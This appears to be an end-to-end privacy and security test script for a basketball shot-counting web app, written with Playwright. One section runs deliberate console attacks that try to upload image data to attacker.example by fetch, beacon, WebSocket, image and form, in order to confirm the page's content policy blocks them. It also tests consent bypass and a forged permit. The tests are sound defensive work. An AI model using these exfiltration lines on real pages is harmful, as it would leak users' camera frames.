"""End-to-end and security checks in real Chrome. Usage: python3 tests/browser.py clip.mp4 cam.y4m outdir"""
import sys, json, subprocess, time, pathlib, shutil, tempfile
from playwright.sync_api import sync_playwright
root = pathlib.Path(__file__).resolve().parent.parent; clip, cam, out = sys.argv[1], sys.argv[2], pathlib.Path(sys.argv[3]); out.mkdir(exist_ok=True, parents=True); log = []
def check(name, ok, detail=""): log.append(dict(check=name, passed=bool(ok), detail=str(detail))); print("PASS" if ok else "FAIL", name, "|", detail)
def serve(port, folder="./app/"):
    import os; return subprocess.Popen(["node", "serve.mjs", str(port)], cwd=root, env={**os.environ, "ROOT": folder}, stdout=subprocess.DEVNULL)
def begin(pg, group="U14 Group B"):
    pg.get_by_role("button", name="New session").first.click(); pg.select_option("#group", group)
def consent(pg): [pg.check("#c-" + k) for k in ("written", "optOut", "device")]
def place(pg, x, y, r):
    b = pg.locator(".stage canvas").bounding_box(); w = 960; pg.mouse.click(b["x"] + x / w * b["width"], b["y"] + y / w * b["width"])
    pg.evaluate("r=>{const e=document.getElementById('size');e.value=r;e.dispatchEvent(new Event('input'))}", r)
a = serve(8091); bad = pathlib.Path(tempfile.mkdtemp()) / "app"; shutil.copytree(root / "app", bad); m = bad / "model/ball.onnx"; d = bytearray(m.read_bytes()); d[len(d) // 2] ^= 1; m.write_bytes(d); b2 = serve(8092, str(bad) + "/"); time.sleep(1)
try:
    with sync_playwright() as p:
        B = p.chromium.launch(channel="chrome", args=["--use-fake-ui-for-media-stream", "--use-fake-device-for-media-stream", f"--use-file-for-fake-video-capture={cam}"])
        cx = B.new_context(viewport=dict(width=390, height=844), device_scale_factor=2, record_video_dir=str(out / "vid"), record_video_size=dict(width=390, height=844)); cx.set_default_timeout(240000); pg = cx.new_page(); errs = []; reqs = []
        pg.on("pageerror", lambda e: errs.append(str(e))); pg.on("console", lambda m: errs.append(m.text) if m.type == "error" else None); pg.on("request", lambda r: reqs.append(r.url))
        pg.goto("http://localhost:8091/"); pg.wait_for_selector("h1"); pg.screenshot(path=out / "01-start.png"); begin(pg)
        check("Start button is off until consent is ticked", pg.get_by_role("button", name="Start session").is_disabled()); pg.screenshot(path=out / "02-consent-off.png")
        pg.evaluate("()=>{const b=[...document.querySelectorAll('button')].find(b=>b.textContent==='Start session');b.disabled=false;b.click()}"); pg.wait_for_selector("[role=alert]")
        check("Forcing the button on with developer tools is still refused", "Consent has not been confirmed" in pg.inner_text("[role=alert]"), pg.inner_text("[role=alert]")); pg.locator("[role=alert]").scroll_into_view_if_needed(); pg.screenshot(path=out / "03-consent-bypass.png")
        consent(pg); pg.screenshot(path=out / "04-consent-on.png"); pg.get_by_role("button", name="Start session").click(); pg.wait_for_selector("#clip", state="attached"); pg.screenshot(path=out / "05-source.png")
        pg.set_input_files("#clip", clip); pg.wait_for_selector("#count"); time.sleep(.4); place(pg, 622, 181, 21); time.sleep(.3); pg.screenshot(path=out / "06-align.png"); mark = len(reqs)
        pg.click("#count"); pg.wait_for_function("()=>document.querySelector('progress')?.value>.16", timeout=60000); pg.screenshot(path=out / "07-counting.png"); pg.wait_for_function("()=>document.querySelector('progress')?.value>.765"); pg.screenshot(path=out / "08-made.png")
        pg.wait_for_selector("#save", timeout=120000); time.sleep(.4); pg.screenshot(path=out / "09-review.png", full_page=True); check("Clip session finds all five shots", pg.inner_text("h1") == "5 shots found", pg.inner_text(".shots").replace("\n", " ")[:0] or pg.inner_text("h1"))
        ext = [u for u in reqs[mark:] if not u.startswith(("http://localhost:8091/", "blob:"))]; check("No request leaves the page's own site while analysing", not ext, f"{len(reqs) - mark} requests during analysis: " + ", ".join(sorted({u.split('/')[-1] if u.startswith('http') else 'the local clip' for u in reqs[mark:]})))
        pg.click("#save"); pg.wait_for_selector(".big"); saved = pg.evaluate("()=>JSON.stringify(localStorage)"); check("Only scores are saved", all(k not in saved for k in ("blob", "data:", "points", "frame")), saved)
        check("Clip is released after saving", pg.evaluate("async()=>!document.querySelector('video')"))
        pg.evaluate("""()=>{const s=JSON.parse(localStorage['rimcount.sessions']);const d=n=>new Date(Date.now()-n*864e5).toISOString().slice(0,10);localStorage['rimcount.sessions']=JSON.stringify([[21,14,34],[14,17,38],[7,21,40]].map(([n,m,a])=>({date:d(n),group:s[0].group,drill:s[0].drill,makes:m,attempts:a,unsure:0})).concat(s))}"""); pg.reload(); pg.wait_for_selector(".bars"); pg.screenshot(path=out / "10-results.png")
        pg.goto("http://localhost:8091/#privacy"); pg.wait_for_function("()=>document.querySelectorAll('.res').length===4", timeout=10000); pg.screenshot(path=out / "11-privacy.png", full_page=True); t = pg.inner_text("main"); check("All four in-app privacy checks pass", t.count("Pass:") == 4, " / ".join(l for l in t.split("\n") if "locked" in l))
        # deliberate attacks from the console
        r = pg.evaluate("""async()=>{const o={},c=document.createElement('canvas'),blob=await new Promise(r=>c.toBlob(r)),u='attacker.example/frame';
          const go={fetch:()=>fetch('https://'+u,{method:'POST',body:blob}).catch(()=>{}),beacon:()=>navigator.sendBeacon('https://'+u,blob),websocket:()=>new WebSocket('wss://'+u),image:()=>{new Image().src='https://'+u},form:()=>{const f=document.createElement('form');f.action='https://'+u;f.method='post';document.body.append(f);f.submit()}};
          for(const k in go){o[k]=await new Promise(r=>{const l=e=>r('blocked by policy: '+e.effectiveDirective);document.addEventListener('securitypolicyviolation',l,{once:true});try{go[k]()}catch{}setTimeout(()=>{document.removeEventListener('securitypolicyviolation',l);r('NOT BLOCKED BY POLICY')},1200)})}return o}"""); check("Uploads by fetch, beacon, WebSocket, image and form are all blocked by the page's own policy", all(v.startswith("blocked by policy") for v in r.values()), json.dumps(r))
        r = pg.evaluate("""async()=>{const P=await import('/core/pipeline.js');try{new P.Analyser({}, {group:'U14 Group B',drill:'Free throws',at:1},{x:1,y:1,r:9},()=>{});return 'RAN'}catch(e){return e.message}}"""); check("Analyser refuses a forged consent permit", r != "RAN", r)
        expected = [e for e in errs if "Content Security Policy" in e or "attacker.example" in e or "example.com" in e or "ERR_" in e]; check("No unexpected page errors", len(errs) == len(expected), [e for e in errs if e not in expected][:3]); cx.close()
        # live camera
        cx = B.new_context(viewport=dict(width=390, height=844), device_scale_factor=2, permissions=["camera"]); pg = cx.new_page(); pg.goto("http://localhost:8091/"); begin(pg, "Adults Group A"); consent(pg); pg.get_by_role("button", name="Start session").click(); pg.get_by_role("button", name="Use the camera").click(); pg.wait_for_selector("#count"); time.sleep(.5)
        w = pg.evaluate("()=>document.querySelector('.stage canvas').width"); b = pg.locator(".stage canvas").bounding_box(); pg.mouse.click(b["x"] + 622 / 960 * b["width"], b["y"] + 181 / 960 * b["width"]); pg.evaluate("r=>{const e=document.getElementById('size');e.value=r;e.dispatchEvent(new Event('input'))}", 21 * w / 960); pg.click("#count"); time.sleep(17); pg.screenshot(path=out / "12-live.png"); tl = pg.inner_text(".tally").replace("\n", " "); msg = pg.inner_text("main p.small"); pg.click("#stop"); pg.wait_for_selector("text=found"); check("Live camera mode finds shots (camera fed with the test clip)", "No shots" not in pg.inner_text("h1"), f"{pg.inner_text('h1')}; {tl}; {msg}"); cx.close()
        # tampered model
        cx = B.new_context(viewport=dict(width=390, height=844), device_scale_factor=2); pg = cx.new_page(); pg.goto("http://localhost:8092/"); begin(pg); consent(pg); pg.get_by_role("button", name="Start session").click(); pg.set_input_files("#clip", clip); pg.wait_for_selector("#count"); pg.click("#count"); pg.wait_for_selector("[role=alert]"); t = pg.inner_text("[role=alert]"); check("Model with one flipped bit is refused", "integrity" in t, t); pg.screenshot(path=out / "13-tampered.png"); cx.close(); B.close()
finally: a.terminate(); b2.terminate()
json.dump(log, open(out / "browser-checks.json", "w"), indent=1); sys.exit(any(not l["passed"] for l in log))
